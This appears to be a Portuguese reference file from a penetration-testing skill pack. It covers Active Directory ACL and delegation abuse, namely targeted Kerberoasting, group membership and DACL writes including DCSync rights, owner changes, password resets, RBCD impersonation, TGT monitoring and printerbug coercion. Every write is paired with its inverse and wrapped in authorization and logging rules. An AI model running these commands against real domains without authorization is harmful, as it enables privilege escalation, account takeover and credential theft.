# ACL e delegation: comandos, cada escrita com o inverso

Serve ao passo 9 do `SKILL.md`. Toda escrita abaixo exige item nominal em "Persistência e modificações" e entra na tabela de alterações do `log.md` antes de ser executada. Procure pelo direito que a aresta mostra.

Credencial nos exemplos: `corp.local/<user>:'<senha>'`; com hash, troque por `-hashes :<NT>`.

## Antes de qualquer escrita em DACL: cópia

```bash
dacledit.py -action backup -file dacl-<objeto>.bak -target '<objeto>' corp.local/<user>:'<senha>' -dc-ip <dc>
# volta ao estado copiado:
dacledit.py -action restore -file dacl-<objeto>.bak corp.local/<user>:'<senha>' -dc-ip <dc>
```

## GenericWrite ou GenericAll sobre usuário: Kerberoast dirigido

Acrescenta um SPN, pede o ticket, remove o SPN. Não troca a senha.

```bash
# não verificado nesta revisão (bloodyAD não estava instalado); confira `bloodyAD set object -h`
bloodyAD -d corp.local -u <user> -p '<senha>' --host <dc> set object <vitima> servicePrincipalName -v 'prova/<id-do-engajamento>'
GetUserSPNs.py corp.local/<user>:'<senha>' -dc-ip <dc> -request-user <vitima> -outputfile kerb-<vitima>.txt
# inverso: restaurar o valor anterior do atributo (vazio, se não havia SPN)
bloodyAD -d corp.local -u <user> -p '<senha>' --host <dc> set object <vitima> servicePrincipalName
```

Leia `servicePrincipalName` da vítima antes e guarde o valor: se já havia SPN, o inverso é regravar a lista original, não esvaziar.

## AddMember ou GenericAll sobre grupo

```bash
net rpc group addmem '<grupo>' '<user>' -U 'corp.local/<user>%<senha>' -S <dc>
net rpc group members '<grupo>' -U 'corp.local/<user>%<senha>' -S <dc>         # conferência
# inverso:
net rpc group delmem '<grupo>' '<user>' -U 'corp.local/<user>%<senha>' -S <dc>
```

A associação só vale em tickets emitidos depois: peça novo TGT. Remova-se assim que a prova estiver registrada.

## WriteDacl

Escreva a menor ACE que prova o ponto, sobre o menor objeto.

```bash
dacledit.py -action write -rights WriteMembers -principal <user> -target '<grupo>' corp.local/<user>:'<senha>' -dc-ip <dc>
# inverso:
dacledit.py -action remove -rights WriteMembers -principal <user> -target '<grupo>' corp.local/<user>:'<senha>' -dc-ip <dc>
```

Conceder direito de replicação na raiz do domínio (`-rights DCSync -target-dn 'DC=corp,DC=local'`) é a mesma operação com alcance máximo: só com o gate de DCSync, e a remoção (`-action remove` com os mesmos argumentos) é feita logo após a prova.

## WriteOwner

```bash
owneredit.py -action read  -target '<objeto>' corp.local/<user>:'<senha>' -dc-ip <dc>     # anote o dono original
owneredit.py -action write -new-owner <user> -target '<objeto>' corp.local/<user>:'<senha>' -dc-ip <dc>
# inverso:
owneredit.py -action write -new-owner '<dono_original>' -target '<objeto>' corp.local/<user>:'<senha>' -dc-ip <dc>
```

Devolver a posse pode exigir direito que você só tem enquanto é dono com `WriteDacl`: teste o inverso em seguida, não no fim do engajamento.

## ForceChangePassword — irreversível

```bash
net rpc password '<conta_de_teste>' '<senha_nova>' -U 'corp.local/<user>%<senha>' -S <dc>
```

Não existe inverso: o valor anterior não pode ser regravado. Em conta real, o dono perde o acesso, e serviços que usam a conta param. Use só na conta de teste que o contrato nomear; em conta real, o resultado é "identificado, não explorado", com a ACE lida como evidência.

## Escrita em computador: RBCD

Precisa de uma conta com SPN que você controle. Criar conta de máquina depende de `ms-DS-MachineAccountQuota` (leia o valor antes; o padrão é 10, e muitos domínios zeram).

```bash
addcomputer.py -computer-name 'PT-<id>$' -computer-pass '<senha_longa>' corp.local/<user>:'<senha>' -dc-ip <dc>
rbcd.py -delegate-from 'PT-<id>$' -delegate-to '<ALVO>$' -action read  corp.local/<user>:'<senha>' -dc-ip <dc>   # estado anterior
rbcd.py -delegate-from 'PT-<id>$' -delegate-to '<ALVO>$' -action write corp.local/<user>:'<senha>' -dc-ip <dc>
getST.py -spn 'cifs/<alvo>.corp.local' -impersonate <conta_autorizada> -dc-ip <dc> 'corp.local/PT-<id>$:<senha_longa>'

# inversos:
rbcd.py -delegate-from 'PT-<id>$' -delegate-to '<ALVO>$' -action remove corp.local/<user>:'<senha>' -dc-ip <dc>
addcomputer.py -delete -computer-name 'PT-<id>$' corp.local/<conta_com_direito>:'<senha>' -dc-ip <dc>
```

- Nome da conta de máquina identificável do engajamento, não disfarçado.
- Quem cria a conta de máquina em geral não consegue apagá-la: a exclusão pede direito de administração. Se não tiver, registre como pendência com o nome exato para o cliente remover.
- `-action remove` tira só a sua entrada; `flush` apaga o atributo inteiro e destrói delegation legítima que já existisse.
- Contas em `Protected Users` ou marcadas como sensíveis não podem ser personificadas: escolha `-impersonate` pela leitura do grupo, e registre a recusa como motivo de descarte, não como erro.

O ticket obtido é usado conforme `post-exploitation` (pass-the-ticket e exec remoto são de lá).

## Constrained delegation

Com a senha ou o hash da conta que tem `msDS-AllowedToDelegateTo`, peça ticket para o serviço listado. Não altera o alvo.

```bash
getST.py -spn '<spn_listado>' -impersonate <conta_autorizada> -dc-ip <dc> corp.local/<conta_svc>:'<senha>'
```

## Unconstrained delegation

Num host com `TRUSTED_FOR_DELEGATION` que você já controla como SYSTEM, os TGTs de quem autentica nele ficam em memória.

```
Rubeus.exe monitor /interval:5 /nowrap        :: observa TGTs que chegam
```

Esperar uma autenticação legítima não altera nada. Forçar a autenticação é coerção: gate próprio e alvo nomeado.

```bash
printerbug.py 'corp.local/<user>:<senha>'@<alvo_nomeado> <host_com_delegation>     # não conferido nesta revisão
```

O TGT de uma conta de máquina de DC dá direito de replicação: a partir daí vale o gate de DCSync.

## GPO

Não há comando aqui. Alterar GPO alcança todo host do escopo dela; com item nominal, use a ferramenta escolhida com o operador, guarde cópia da GPO antes e restaure a versão anterior depois.
